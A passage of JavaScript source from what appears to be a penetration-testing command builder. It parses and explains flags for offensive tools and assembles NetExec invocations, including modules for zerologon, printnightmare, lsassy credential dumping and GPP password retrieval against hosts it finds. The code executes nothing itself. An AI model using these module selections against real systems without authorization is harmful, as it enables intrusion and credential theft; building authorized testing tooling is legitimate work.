/*!
 * obol engine - toolkit.js - the glue the revamped Tools surface runs on (pure, Node-safe, tested).
 *
 * Three jobs, all presentation-only (they never execute, never touch the ranker or the move graph):
 *   1. RECIPES   - named field PRESETS per builder (OBOL.TOOL_RECIPES): list them, and apply one to a
 *                  builder's value set (recipe values over the builder's autofilled defaults).
 *   2. GLOSSARY  - turn any compiled or hand-edited command into a flag-by-flag teaching list
 *                  (OBOL.TOOL_GLOSSARY): tokenize, recognize flags/subcommands, return [{token,gloss}].
 *   3. STATIONS  - group substitute tools by the JOB they do (OBOL.STATIONS): resolve a station's
 *                  engines to live builders, and carry shared parameter values across an engine swap.
 *
 * Attaches to OBOL.toolkit with the usual module pattern so it runs in the browser, a Worker, and Node.
 */
(function (root) {
  'use strict';
  var OBOL = root.OBOL = root.OBOL || {};

  function arr(v) { return Array.isArray(v) ? v : []; }
  function text(v) { return String(v == null ? '' : v); }

  // ---------------------------------------------------------------- recipes --
  function recipesFor(builderId) { return arr((OBOL.TOOL_RECIPES || {})[builderId]).slice(); }
  function recipeById(builderId, recipeId) {
    return recipesFor(builderId).filter(function (r) { return r.id === recipeId; })[0] || null;
  }
  // applyRecipe(builder, recipe, context) -> a fresh values object: the builder's autofilled defaults
  // with the recipe's values laid on top. Explicit recipe values win; everything else keeps its
  // autofill (so the engagement's target/url still flows in). The form adopts this wholesale (Option B).
  function applyRecipe(builder, recipe, context) {
    var TB = OBOL.toolbuilder;
    var base = TB ? TB.defaultsFor(builder, context || {}) : {};
    var out = {};
    Object.keys(base).forEach(function (k) { out[k] = base[k]; });
    var vals = (recipe && recipe.values) || {};
    Object.keys(vals).forEach(function (k) { out[k] = vals[k]; });
    return out;
  }
  // which recipe (if any) a value set currently matches, so the UI can highlight the active tile and
  // fall back to "Custom" once the operator edits a field a recipe pinned. When one recipe's values are
  // a subset of another's (ntlm vs ntlm+rules), the MOST SPECIFIC match wins (most pinned keys), so a
  // broader recipe never shadows the exact one the operator applied.
  function matchingRecipe(builder, values) {
    var recipes = recipesFor(builder && builder.id), best = null, bestKeys = -1;
    for (var i = 0; i < recipes.length; i++) {
      var vals = recipes[i].values || {}, ok = true, n = 0;
      for (var k in vals) { if (Object.prototype.hasOwnProperty.call(vals, k)) { n++; if (text(values[k]) !== text(vals[k])) { ok = false; break; } } }
      if (ok && n > bestKeys) { best = recipes[i].id; bestKeys = n; }
    }
    return best;
  }

  // ---------------------------------------------------------------- glossary --
  function findGlossKey(G, candidate) {
    if (!candidate) return null;
    if (G[candidate]) return candidate;
    var low = String(candidate).toLowerCase();
    if (G[low]) return low;
    var keys = Object.keys(G);
    for (var i = 0; i < keys.length; i++) {
      if (keys[i].toLowerCase() === low) return keys[i];
    }
    var aliases = {
      'godpotato-net4': 'godpotato',
      'godpotato-net2': 'godpotato',
      'printspoofer64': 'printspoofer',
      'printspoofer32': 'printspoofer',
      'juicypotatong': 'juicypotatong',
      'sweetpotato': 'sweetpotato',
      'runascs_net2': 'runascs',
      'pspy64': 'pspy',
      'pspy32': 'pspy',
      'evilwinrm': 'evil-winrm',
      'nc-penelope': 'nc',
      'proxychains4': 'proxychains'
    };
    if (aliases[low] && G[aliases[low]]) return aliases[low];
    return null;
  }
  // The tool name to look glossary keys up under, given the command's first token and the builder.
  function glossToolName(firstToken, builder) {
    var G = OBOL.TOOL_GLOSSARY || {};
    var base = text(firstToken).split(/[\\/]/).pop().replace(/^\.\//, '').replace(/\.(exe|sh|py)$/i, '');
    var direct = findGlossKey(G, base);
    if (direct) return direct;
    // builder.tool may be a slash list ("gobuster/feroxbuster"); try each, plus equips.
    var fromBuilder = text(builder && builder.tool).split('/');
    for (var i = 0; i < fromBuilder.length; i++) {
      var bk = findGlossKey(G, fromBuilder[i].trim());
      if (bk) return bk;
    }
    var eq = arr(builder && builder.equips);
    for (var j = 0; j < eq.length; j++) {
      var ek = findGlossKey(G, text(eq[j]).replace(/\.(exe|sh|py)$/i, ''));
      if (ek) return ek;
    }
    return base.toLowerCase();
  }
  // Split a command string into tokens, honoring single/double quotes (so a quoted header stays one
  // token and its inner spaces do not masquerade as flags).
  function tokenize(cmd) {
    var out = [], re = /"(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*'|\S+/g, m;
    while ((m = re.exec(text(cmd)))) out.push(m[0]);
    return out;
  }
  var NXC_PROTOS = { smb: 1, ldap: 1, winrm: 1, mssql: 1, rdp: 1, ssh: 1, ftp: 1, wmi: 1, vnc: 1, nfs: 1 };
  var NXC_BINS = { nxc: 1, netexec: 1, crackmapexec: 1, cme: 1 };

  function unquoteToken(tok) {
    var s = text(tok);
    if ((s.charAt(0) === "'" && s.charAt(s.length - 1) === "'") || (s.charAt(0) === '"' && s.charAt(s.length - 1) === '"')) {
      return s.slice(1, -1);
    }
    return s;
  }

  // glossCommand(cmd, builder) -> [{token, flag, gloss}] for every token whose flag is in the tool's
  // glossary. Recognizes `-mc`, `--format=x` (keyed under `--format`), a subcommand word (gobuster
  // `dir`, kerbrute `userenum`), and full context-sensitive NetExec tokenization (`proto:<proto>`,
  // `-M mod1,mod2` -> `mod:<name>`, `-o KEY=VAL` -> `opt:<KEY>`, `<proto>:<flag>` overrides) without
  // false-matching positional usernames or hostnames.
  function glossCommand(cmd, builder) {
    var toks = tokenize(cmd);
    if (!toks.length) return [];
    var out = [], seen = {};
    var execIdx = 0;
    while (execIdx < toks.length) {
      var rawPre = unquoteToken(toks[execIdx]);
      if (rawPre === 'sudo') {
        if (!seen.sudo) {
          out.push({ token: 'sudo', flag: 'sudo', gloss: 'Run with root privileges (required to bind privileged local ports < 1024 on Kali).' });
          seen.sudo = 1;
        }
        execIdx++;
        continue;
      }
      if (rawPre === 'env' || rawPre === 'nohup' || rawPre === 'exec') {
        execIdx++;
        continue;
      }
      if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(rawPre)) {
        var envKey = rawPre.slice(0, rawPre.indexOf('='));
        if (envKey === 'KRB5CCNAME' && !seen['env:KRB5CCNAME']) {
          seen['env:KRB5CCNAME'] = 1;
          out.push({
            token: toks[execIdx],
            flag: 'KRB5CCNAME=...',
            gloss: 'Points Kerberos tools at the active .ccache ticket file on Kali so --use-kcache / -k authenticates without a password.'
          });
        }
        execIdx++;
        continue;
      }
      break;
    }
    if (execIdx >= toks.length) return out;

    var G = OBOL.TOOL_GLOSSARY || {};
    var toolName = glossToolName(unquoteToken(toks[execIdx]), builder);
    var dict = G[toolName] || {};
    var fallback = (toolName === 'rustscan') ? (G.nmap || null) : null;
    var isNxc = Boolean(NXC_BINS[toolName] || (dict && dict['proto:smb']));

    if (isNxc) {
      var activeProto = '';
      var lastMod = '';
      // Pre-scan for the positional protocol word so global switches before protocol still know activeProto
      for (var pIdx = execIdx + 1; pIdx < toks.length; pIdx++) {
        var pCand = unquoteToken(toks[pIdx]).toLowerCase();
        if (NXC_PROTOS[pCand]) { activeProto = pCand; break; }
      }
      var protoEmitted = false;
      var expectMod = false;
      var inModOpt = false;
      var skipCount = 0;
      var VALUE_FLAGS = {
        '-u': 1, '--username': 1, '-p': 1, '--password': 1, '-H': 1, '--hash': 1,
        '-d': 1, '--domain': 1, '--port': 1, '--kdcHost': 1, '--aesKey': 1,
        '--pfx-cert': 1, '--pfx-pass': 1, '--pfx-base64': 1, '--pem-cert': 1, '--pem-key': 1,
        '--key-file': 1, '--dns-server': 1, '--dns-timeout': 1, '-t': 1, '--threads': 1,
        '--timeout': 1, '--jitter': 1, '--darrell': 1, '--share': 1, '--ls': 1, '--dir': 1,
        '--cat': 1, '-x': 1, '-X': 1, '-q': 1, '--query': 1, '--exec-method': 1, '--codec': 1,
        '--asreproast': 1, '--kerberoasting': 1, '-c': 1, '--collection': 1, '--user': 1,
        '--groups': 0, '--users': 0, '--rid-brute': 0, '--screentime': 1, '--vnc-sleep': 1,
        '--wmi': 1, '--wmi-namespace': 1, '--delegate': 1, '--spn': 1, '--mkfile': 1, '--pvk': 1
      };
      var emitModNames = function (rawModStr) {
        var cleaned = unquoteToken(rawModStr);
        cleaned.split(',').forEach(function (part) {
          var m = part.trim();
          if (!m) return;
          var mLow = m.toLowerCase();
          lastMod = mLow;
          var gMod = dict['mod:' + mLow] || dict['mod:' + mLow.replace(/_/g, '-')] || dict['mod:' + mLow.replace(/-/g, '_')];
          var seenKey = 'mod:' + mLow;
          if (gMod && !seen[seenKey]) {
            seen[seenKey] = 1;
            out.push({ token: m, flag: '-M ' + m, gloss: gMod });
          }
        });
      };
      var emitOptPair = function (rawTok) {
        var unq = unquoteToken(rawTok);
        var eq = unq.indexOf('=');
        if (eq <= 0) return false;
        var optKey = unq.slice(0, eq).trim();
        if (!/^[A-Za-z0-9_.-]+$/.test(optKey)) return false;
        var optUp = optKey.toUpperCase();
        var gOpt = (lastMod && (dict['opt:' + lastMod + ':' + optKey] || dict['opt:' + lastMod + ':' + optUp]))
          || dict['opt:' + optKey]
          || dict['opt:' + optUp]
          || ('Sets module option ' + optKey + ' for the active NetExec module.');
        var seenKey = 'opt:' + (lastMod ? (lastMod + ':') : '') + optUp;
        if (!seen[seenKey]) {
          seen[seenKey] = 1;
          out.push({ token: rawTok, flag: '-o ' + optKey, gloss: gOpt });
        }
        return true;
      };

      for (var ni = execIdx + 1; ni < toks.length; ni++) {
        var tok = toks[ni];
        var unq = unquoteToken(tok);

        if (expectMod) {
          expectMod = false;
          emitModNames(tok);
          continue;
        }
        if (inModOpt) {
          if (!/^-/.test(unq) && emitOptPair(tok)) continue;
          inModOpt = false;
        }
        if (skipCount > 0 && !/^-/.test(unq)) {
          skipCount--;
          continue;
        }
        skipCount = 0;

        if (!protoEmitted && !/^-/.test(unq) && NXC_PROTOS[unq.toLowerCase()]) {
          var pLow = unq.toLowerCase();
          activeProto = pLow;
          protoEmitted = true;
          var pGloss = dict['proto:' + pLow];
          if (pGloss && !seen['proto:' + pLow]) {
            seen['proto:' + pLow] = 1;
            out.push({ token: tok, flag: pLow, gloss: pGloss });
          }
          continue;
        }

        // Never match positional non-flag arguments (usernames, targets, passwords, shares) in NetExec
        if (!/^-/.test(unq)) continue;

        var flagKey = unq;
        var inlineVal = '';
        var eqIdx = unq.indexOf('=');
        if (eqIdx > 0 && /^--?/.test(unq)) {
          flagKey = unq.slice(0, eqIdx);
          inlineVal = unq.slice(eqIdx + 1);
        }

        if (flagKey === '-M' || flagKey === '--module') {
          var mFlagGloss = dict[flagKey] || dict['-M'];
          if (mFlagGloss && !seen['-M']) {
            seen['-M'] = 1;
            out.push({ token: flagKey, flag: flagKey, gloss: mFlagGloss });
          }
          if (inlineVal) emitModNames(inlineVal);
          else expectMod = true;
          continue;
        }

        if (flagKey === '-o') {
          var oFlagGloss = dict['-o'];
          if (oFlagGloss && !seen['-o']) {
            seen['-o'] = 1;
            out.push({ token: '-o', flag: '-o', gloss: oFlagGloss });
          }
          if (inlineVal) emitOptPair(inlineVal);
          inModOpt = true;
          continue;
        }

        var fGloss = (activeProto && dict[activeProto + ':' + flagKey]) || dict[flagKey];
        if (fGloss !== undefined) {
          var dedupKey = (activeProto && dict[activeProto + ':' + flagKey]) ? (activeProto + ':' + flagKey) : flagKey;
          if (!seen[dedupKey]) {
            seen[dedupKey] = 1;
            out.push({ token: tok, flag: flagKey, gloss: fGloss });
          }
        }
        if (!inlineVal) {
          if (flagKey === '--put-file' || flagKey === '--get-file') skipCount = 2;
          else if (VALUE_FLAGS[flagKey]) skipCount = 1;
        }
      }
      return out;
    }

    var subConsumed = false;
    toks.forEach(function (tok, i) {
      if (i <= execIdx) return; // skip wrappers + executable
      var unq = unquoteToken(tok);
      var key = unq;
      var gloss = dict[key];
      if (gloss === undefined && unq.indexOf('=') > 0 && /^--?/.test(unq)) {
        key = unq.slice(0, unq.indexOf('=')); // --format=x or -c=false
        gloss = dict[key];
      }
      if (gloss === undefined && unq.charAt(0) === '/' && unq.indexOf(':') > 0) {
        var slashKey = unq.slice(0, unq.indexOf(':') + 1); // /v:, /u:, /p:, /pth:, /drive:, /sec:
        if (dict[slashKey] !== undefined) {
          key = slashKey;
          gloss = dict[slashKey];
        }
      }
      if (gloss === undefined && !/^-/.test(unq) && unq.charAt(0) !== '/' && unq.charAt(0) !== '+' && !subConsumed) {
        gloss = dict[unq.toLowerCase()] !== undefined ? dict[unq.toLowerCase()] : dict[unq]; // bare subcommand
        if (gloss !== undefined) {
          key = dict[unq.toLowerCase()] !== undefined ? unq.toLowerCase() : unq;
          subConsumed = true;
        }
      }
      if (gloss === undefined && fallback) {
        gloss = fallback[key];
        if (gloss === undefined && !/^-/.test(unq) && !subConsumed) {
          gloss = fallback[unq.toLowerCase()];
          if (gloss !== undefined) subConsumed = true;
        }
      }
      if (gloss === undefined && /^-[A-Za-z]{2,}$/.test(unq)) {
        // Expand clustered short flags like -lvnp or -av when individual flags exist in dict
        for (var ci = 1; ci < unq.length; ci++) {
          var sf = '-' + unq.charAt(ci);
          var sg = dict[sf] || (fallback && fallback[sf]);
          if (sg !== undefined && !seen[sf]) {
            seen[sf] = 1;
            out.push({ token: sf, flag: sf, gloss: sg });
          }
        }
        return;
      }
      if (gloss === undefined) return;
      if (seen[key]) return;
      seen[key] = 1;
      out.push({ token: tok, flag: key, gloss: gloss });
    });
    return out;
  }
  function hasGlossary(toolOrBuilder) {
    var G = OBOL.TOOL_GLOSSARY || {};
    if (toolOrBuilder && typeof toolOrBuilder === 'object') {
      if (findGlossKey(G, toolOrBuilder.tool)) return true;
      var parts = text(toolOrBuilder.tool).split('/');
      for (var i = 0; i < parts.length; i++) { if (findGlossKey(G, parts[i].trim())) return true; }
      var eq = arr(toolOrBuilder.equips);
      for (var j = 0; j < eq.length; j++) { if (findGlossKey(G, text(eq[j]).replace(/\.(exe|sh|py)$/i, ''))) return true; }
      return false;
    }
    var raw = text(toolOrBuilder);
    if (findGlossKey(G, raw)) return true;
    var sp = raw.split('/');
    for (var k = 0; k < sp.length; k++) { if (findGlossKey(G, sp[k].trim())) return true; }
    return false;
  }

  // ---------------------------------------------------------------- stations --
  function stations() { return arr(OBOL.STATIONS).slice(); }
  function stationById(id) { return stations().filter(function (s) { return s.id === id; })[0] || null; }
  // The builders a station's engines resolve to, in the station's declared order, filtered to those
  // that actually exist in the TOOLSET (so a not-yet-built engine is silently skipped until it lands).
  function stationBuilders(station) {
    var byId = {}; arr(OBOL.TOOLSET).forEach(function (b) { byId[b.id] = b; });
    return arr(station && station.engines).map(function (e) {
      return byId[e.builderId] ? { engine: e, builder: byId[e.builderId] } : null;
    }).filter(Boolean);
  }
  // Carry shared parameter VALUES across an engine swap: for each of the station's sharedParams, copy
  // the value out of the old engine's field (via its sharedMap) and into the new engine's field. Keeps
  // the url / wordlist / extensions the operator set when they switch ffuf -> gobuster.
  function carryShared(station, fromEngine, toEngine, fromValues) {
    var out = {};
    arr(station && station.sharedParams).forEach(function (param) {
      var fromField = (fromEngine && fromEngine.sharedMap && fromEngine.sharedMap[param]) || param;
      var toField = (toEngine && toEngine.sharedMap && toEngine.sharedMap[param]) || param;
      var v = (fromValues || {})[fromField];
      if (v !== undefined && v !== '') {
        if (param === 'url' && station && station.id === 'web-content') {
          var wantsFuzz = !toEngine || (toEngine.builderId !== 'tb-dirsearch' && toField === 'url');
          if (wantsFuzz && toField === 'url' && String(v).indexOf('FUZZ') === -1) {
            v = String(v).replace(/\/+$/, '') + '/FUZZ';
          } else if (toField === 'target' || (toEngine && toEngine.builderId === 'tb-dirsearch')) {
            v = String(v).replace(/\/+FUZZ\b.*$/i, '');
          }
        }
        out[toField] = v;
      }
    });
    return out;
  }
  // The engine a station should default to for the current facts: an engine whose `whenFact` kind is
  // present wins (stack-aware default), else the station's declared default, else the first engine.
  function defaultEngine(station, factKinds) {
    var kinds = {};
    if (Array.isArray(factKinds)) factKinds.forEach(function (k) { kinds[k] = 1; });
    else if (factKinds && typeof factKinds === 'object') kinds = factKinds; // FactSet.kinds() object-set

    var engines = arr(station && station.engines);
    for (var i = 0; i < engines.length; i++) { if (engines[i].whenFact && kinds[engines[i].whenFact]) return engines[i].builderId; }
    return (station && station.defaultEngine) || (engines[0] && engines[0].builderId) || null;
  }

  // --------------------------------------------------- NetExec Flagship Station --
  var NXC_DEFAULT_PORTS = {
    smb: [445, 139],
    ldap: [389, 636, 3268, 3269],
    winrm: [5985, 5986],
    mssql: [1433],
    rdp: [3389],
    ssh: [22],
    ftp: [21],
    wmi: [135],
    vnc: [5900, 5901, 5902, 5903],
    nfs: [2049, 111]
  };

  var NXC_SVC_HINTS = {
    smb: /\b(?:microsoft-ds|netbios-ssn|smb|samba|cifs)\b/i,
    ldap: /\b(?:ldap|ldaps|globalcat)\b/i,
    winrm: /\b(?:wsman|winrm|http-rpc-epmap)\b/i,
    mssql: /\b(?:ms-sql|mssql|tds)\b/i,
    rdp: /\b(?:ms-wbt-server|rdp|termsrv)\b/i,
    ssh: /\b(?:ssh|openssh|dropbear)\b/i,
    ftp: /\b(?:ftp|vsftpd|proftpd|pure-ftpd|filezilla)\b/i,
    wmi: /\b(?:msrpc|epmap|dcom|wmi)\b/i,
    vnc: /\b(?:vnc|rfb|tightvnc|tigervnc)\b/i,
    nfs: /\b(?:nfs|nfs_acl|mountd)\b/i
  };

  function nxcStationCatalog() {
    return OBOL.NXC_STATION || null;
  }

  function factListOf(facts) {
    if (!facts) return [];
    if (Array.isArray(facts)) return facts;
    if (Array.isArray(facts.facts)) return facts.facts;
    if (typeof facts.all === 'function') return facts.all();
    return [];
  }

  function resolveNxcPortDots(bctx, facts, eng) {
    var openProtos = {};
    var portByProto = {};
    var customPortByProto = {};
    var fList = factListOf(facts);
    var tgtIp = text(bctx && bctx.target && (bctx.target.ip || bctx.target.value)).trim();
    var tgtHost = text(bctx && bctx.target && bctx.target.hostname).trim().toLowerCase();

    fList.forEach(function (f) {
      if (!f || !f.kind) return;
      var sc = text(f.scope).toLowerCase();
      if (tgtIp && sc.indexOf('host:') === 0) {
        var h = sc.slice(5);
        if (h !== tgtIp.toLowerCase() && (!tgtHost || h !== tgtHost)) return;
      }
      var k = f.kind;
      var v = f.value || {};
      if (k === 'smb.reachable' || k === 'smb.share' || k === 'smb.signing') { openProtos.smb = true; portByProto.smb = portByProto.smb || 445; }
      else if (k === 'ldap.reachable' || k === 'ad.domain_known') { openProtos.ldap = true; portByProto.ldap = portByProto.ldap || 389; }
      else if (k === 'winrm.reachable') { openProtos.winrm = true; portByProto.winrm = portByProto.winrm || 5985; }
      else if (k === 'mssql.reachable' || (k === 'db.session' && /mssql/i.test(text(v.db || v.engine || v.service)))) { openProtos.mssql = true; portByProto.mssql = portByProto.mssql || 1433; }
      else if (k === 'rdp.reachable') { openProtos.rdp = true; portByProto.rdp = portByProto.rdp || 3389; }
      else if (k === 'ssh.reachable') { openProtos.ssh = true; portByProto.ssh = portByProto.ssh || 22; }
      else if (k === 'ftp.reachable' || k === 'ftp.anonymous') { openProtos.ftp = true; portByProto.ftp = portByProto.ftp || 21; }
      else if (k === 'wmi.reachable') { openProtos.wmi = true; portByProto.wmi = portByProto.wmi || 135; }
      else if (k === 'vnc.reachable') { openProtos.vnc = true; portByProto.vnc = portByProto.vnc || 5900; }
      else if (k === 'nfs.reachable' || k === 'nfs.export') { openProtos.nfs = true; portByProto.nfs = portByProto.nfs || 2049; }

      var pNum = parseInt(v.port, 10);
      if (!isNaN(pNum) && pNum > 0) {
        var protoStr = text(v.proto || 'tcp').toLowerCase();
        if (protoStr === 'udp' && pNum !== 111 && pNum !== 2049) return;
        var svcBlob = text(v.service || '') + ' ' + text(v.name || '') + ' ' + text(v.product || '') + ' ' + text(v.banner || '');
        Object.keys(NXC_DEFAULT_PORTS).forEach(function (pr) {
          var defs = NXC_DEFAULT_PORTS[pr];
          if (defs.indexOf(pNum) >= 0) {
            // Avoid marking winrm open solely from generic HTTP on non-5985/5986, which defs already guards
            openProtos[pr] = true;
            if (!portByProto[pr]) portByProto[pr] = pNum;
          } else if (NXC_SVC_HINTS[pr] && NXC_SVC_HINTS[pr].test(svcBlob)) {
            openProtos[pr] = true;
            portByProto[pr] = pNum;
            customPortByProto[pr] = pNum;
          }
        });
      }
    });

    return {
      openProtos: openProtos,
      portByProto: portByProto,
      customPortByProto: customPortByProto
    };
  }

  function isIpv4Literal(s) {
    return /^(\d{1,3}\.){3}\d{1,3}$/.test(text(s).trim());
  }

  function resolveNxcTargetFqdn(targetStr, bctx, eng, facts) {
    var raw = text(targetStr).trim();
    if (!raw) return { value: '', converted: false, missingFqdn: false };
    if (!isIpv4Literal(raw)) {
      var hasDot = raw.indexOf('.') > 0 && !/\/\d{1,2}$/.test(raw);
      return { value: raw, converted: false, missingFqdn: !hasDot };
    }
    var ctx = (bctx && bctx.context) || {};
    var adDom = text(ctx.adDomain || ctx.domain || (eng && eng.params && eng.params.domain)).trim();
    if (adDom === '.') adDom = '';

    var hostCandidate = '';
    if (bctx && bctx.target && (bctx.target.ip === raw || bctx.target.value === raw) && bctx.target.hostname) {
      hostCandidate = text(bctx.target.hostname).trim();
    }
    if (!hostCandidate && eng && Array.isArray(eng.targets)) {
      var tHit = eng.targets.filter(function (t) { return t && t.ip === raw; })[0];
      if (tHit) hostCandidate = text(tHit.fqdn || tHit.hostname || tHit.name).trim();
    }
    var fList = factListOf(facts);
    if (!hostCandidate || hostCandidate.indexOf('.') < 0) {
      for (var i = 0; i < fList.length; i++) {
        var f = fList[i];
        if (!f || !f.value) continue;
        var sc = text(f.scope);
        var matchHost = (sc === 'host:' + raw) || (f.value.ip === raw) || (f.value.host === raw);
        if (!matchHost) continue;
        var fq = text(f.value.fqdn || f.value.dnsHostName || f.value.hostname || '').trim();
        if (fq && !isIpv4Literal(fq)) {
          hostCandidate = fq;
          if (fq.indexOf('.') > 0) break;
        }
        if (!adDom && f.value.domain && f.value.domain !== '.') adDom = text(f.value.domain).trim();
      }
    }
    if (hostCandidate && !isIpv4Literal(hostCandidate)) {
      if (hostCandidate.indexOf('.') > 0) return { value: hostCandidate.toLowerCase(), converted: true, missingFqdn: false };
      if (adDom && adDom.indexOf('.') > 0) return { value: (hostCandidate + '.' + adDom).toLowerCase(), converted: true, missingFqdn: false };
      return { value: hostCandidate, converted: true, missingFqdn: true };
    }
    if (bctx && bctx.unbound) {
      return { value: 'dc01.' + (adDom || 'example.internal'), converted: true, missingFqdn: false };
    }
    return { value: raw, converted: false, missingFqdn: true };
  }

  function collectScopeHosts(bctx, eng, facts) {
    var seen = {}, list = [];
    var lhost = text((bctx && bctx.context && bctx.context.lhost) || (eng && eng.params && eng.params.lhost)).trim();
    function addHost(ip) {
      var s = text(ip).trim();
      if (!s || s === lhost || seen[s]) return;
      seen[s] = 1;
      list.push(s);
    }
    if (eng && Array.isArray(eng.targets)) {
      eng.targets.forEach(function (t) { if (t && (t.ip || t.host)) addHost(t.ip || t.host); });
    }
    if (eng && Array.isArray(eng.scope)) {
      eng.scope.forEach(function (s) { if (isIpv4Literal(s)) addHost(s); });
    }
    factListOf(facts).forEach(function (f) {
      if (!f) return;
      var sc = text(f.scope);
      if (sc.indexOf('host:') === 0) {
        var h = sc.slice(5).trim();
        if (isIpv4Literal(h)) addHost(h);
      }
      if (f.kind === 'host.alive' && f.value && isIpv4Literal(f.value.ip || f.value.host)) {
        addHost(f.value.ip || f.value.host);
      }
    });
    var activeIp = text(bctx && bctx.target && (bctx.target.ip || bctx.target.value)).trim();
    if (activeIp) addHost(activeIp);
    return list;
  }

  function resolveNxcScope(values, bctx, eng, facts) {
    var vals = values || {};
    var proto = text(vals.protocol || 'smb').toLowerCase();
    var mode = text(vals.scopeMode || 'active');
    var authMode = text(vals.authMode || 'password');
    var needsKerbFqdn = (authMode === 'kerberos-cache' || authMode === 'kerberos-aes' || (authMode === 'pkinit-cert' && !(vals.doSchannel && proto === 'ldap')));
    var pe = (OBOL.command && OBOL.command.PREVIEW_EXAMPLES) || {};
    var unbound = Boolean(bctx && bctx.unbound);
    var activeTgt = text((bctx && bctx.target && (bctx.target.ip || bctx.target.value)) || vals.target || '').trim();
    var allHosts = collectScopeHosts(bctx, eng, facts);
    var fList = factListOf(facts);
    var chosen = [];

    if (mode === 'custom') {
      var rawCustom = text(vals.scopeCustom || vals.target || '').trim();
      chosen = rawCustom ? rawCustom.split(/\s+/).filter(Boolean) : [activeTgt || pe.target || '192.0.2.10'];
    } else if (mode === 'all_alive') {
      chosen = allHosts.length ? allHosts.slice() : [activeTgt || pe.target || '192.0.2.10'];
    } else if (mode === 'matching_port') {
      chosen = allHosts.filter(function (h) {
        var subCtx = { target: { ip: h, value: h }, context: (bctx && bctx.context) || {} };
        var dots = resolveNxcPortDots(subCtx, fList, eng);
        return Boolean(dots.openProtos[proto]);
      });
      if (!chosen.length) chosen = [activeTgt || pe.target || '192.0.2.10'];
    } else if (mode === 'untested_cred') {
      var curUser = text(vals.username || (bctx && bctx.context && bctx.context.username)).trim().toLowerCase();
      chosen = allHosts.filter(function (h) {
        var testedAdmin = fList.some(function (f) {
          if (!f || f.scope !== 'host:' + h) return false;
          if (f.kind === 'access.admin') {
            var fu = text(f.value && (f.value.user || f.value.username)).toLowerCase();
            return !curUser || !fu || fu === curUser;
          }
          return false;
        });
        return !testedAdmin;
      });
      if (!chosen.length) chosen = allHosts.length ? allHosts.slice() : [activeTgt || pe.target || '192.0.2.10'];
    } else {
      var baseTgt = activeTgt || pe.target || '192.0.2.10';
      if (proto === 'ldap' && bctx && bctx.context && bctx.context.dcIp && !vals.pinMemberTarget) {
        baseTgt = text(bctx.context.dcIp).trim() || baseTgt;
      }
      chosen = [baseTgt];
    }

    var kerberosConverted = false;
    var missingFqdn = false;
    if (needsKerbFqdn) {
      chosen = chosen.map(function (t) {
        var r = resolveNxcTargetFqdn(t, bctx, eng, fList);
        if (r.converted) kerberosConverted = true;
        if (r.missingFqdn) missingFqdn = true;
        return r.value || t;
      });
    }

    return {
      mode: mode,
      targets: chosen,
      targetArg: chosen.join(' '),
      count: chosen.length,
      unbound: unbound,
      kerberosConverted: kerberosConverted,
      missingFqdn: missingFqdn
    };
  }

  function parseSelectedModules(vals, proto) {
    var cat = nxcStationCatalog();
    var modMap = {};
    if (cat && Array.isArray(cat.modules)) {
      cat.modules.forEach(function (m) { modMap[m.name.toLowerCase()] = m; });
    }
    var raw = [];
    // Legacy/tb-nxc boolean module toggles
    if (vals.doSpider && proto === 'smb') raw.push('spider_plus');
    if (vals.doVulnSweep && proto === 'smb') raw.push('ms17-010', 'smbghost', 'enum_cve');
    if (vals.doCoerceCheck && proto === 'smb') raw.push('spooler', 'webdav');
    if (vals.doZerologon && proto === 'smb') raw.push('zerologon');
    if (vals.doNopac && proto === 'smb') raw.push('nopac');
    if (vals.doPrintnightmare && proto === 'smb') raw.push('printnightmare');
    if (vals.doTimeroast && proto === 'smb') raw.push('timeroast');
    if (vals.doLaps && proto === 'ldap') raw.push('laps');
    if (vals.doGpp && proto === 'smb') raw.push('gpp_password', 'gpp_autologin');
    if (vals.doLsassy && proto === 'smb') raw.push('lsassy');
    if (vals.doVeeam && proto === 'smb') raw.push('veeam', 'mremoteng');
    if (vals.doKeepass && proto === 'smb') raw.push('keepass_discover');
    if (vals.doMaq && proto === 'ldap') raw.push('maq');
    if (vals.doAdcs && proto === 'ldap') raw.push('adcs');
    if (vals.doCertipyFind && proto === 'ldap') raw.push('certipy-find');
    if (vals.doShadowCreds && proto === 'ldap') raw.push('shadow-creds');
    if (vals.doGroupMem && proto === 'ldap') raw.push('groupmembership');
    if (vals.doUserInfo && proto === 'ldap') raw.push('get-info-users');
    if (vals.doUserDesc && proto === 'ldap') raw.push('get-desc-users');
    if (vals.doSccm && proto === 'ldap') raw.push('sccm');
    if (vals.doIoxid && (proto === 'smb' || proto === 'wmi')) raw.push('ioxidresolver');
    if (vals.doEnumInterfaces && proto === 'smb') raw.push('enum_interfaces');
    if (vals.doMssqlPriv && proto === 'mssql') raw.push('mssql_priv');
    if (vals.doEnumLinks && proto === 'mssql') raw.push('enum_links');

    if (Array.isArray(vals.selectedModules)) {
      vals.selectedModules.forEach(function (m) { if (m) raw.push(text(m).trim()); });
    }
    if (vals.moduleName) {
      text(vals.moduleName).split(',').forEach(function (m) {
        var clean = m.trim();
        if (clean) raw.push(clean);
      });
    }
    var seen = {}, out = [];
    raw.forEach(function (m) {
      var low = m.toLowerCase();
      if (low === 'sudo_check') return; // Replaced by native --sudo-check on SSH
      var meta = modMap[low];
      if (meta && Array.isArray(meta.protocols) && meta.protocols.indexOf(proto) < 0) return;
      if (!seen[low]) {
        seen[low] = 1;
        out.push(meta ? meta.name : m);
      }
    });
    return out;
  }

  function compileNxcStation(values, bctx, eng, facts) {
    var TB = OBOL.toolbuilder;
    var sq = (TB && TB.shellQuote) ? TB.shellQuote : function (s) {
      s = String(s == null ? '' : s);
      if (s === '') return "''";
      if (/^[A-Za-z0-9_@%+=:,.\/-]+$/.test(s)) return s;
      return "'" + s.replace(/'/g, "'\\''") + "'";
    };
    var truthy = (TB && TB.truthy) ? TB.truthy : function (v) { return Boolean(v); };

    var nxcBuilder = arr(OBOL.TOOLSET).filter(function (b) { return b && b.id === 'tb-nxc'; })[0] || null;
    var norm = (TB && nxcBuilder) ? TB.autofill(nxcBuilder, bctx || {}, values || {}) : Object.assign({}, values || {});
    // Preserve station-specific keys not declared as formal builder fields
    if (values) {
      ['selectedModules', 'moduleOptionsMap', 'scopeCustom', 'pinMemberTarget', 'lapsAdmin', 'doLoggedOnUsers', 'dpapiMkfile', 'doPutFile', 'doGetFile'].forEach(function (k) {
        if (values[k] !== undefined) norm[k] = values[k];
      });
    }

    var proto = text(norm.protocol || 'smb').toLowerCase();
    if (!NXC_PROTOS[proto]) proto = 'smb';
    var authMode = text(norm.authMode || 'password');
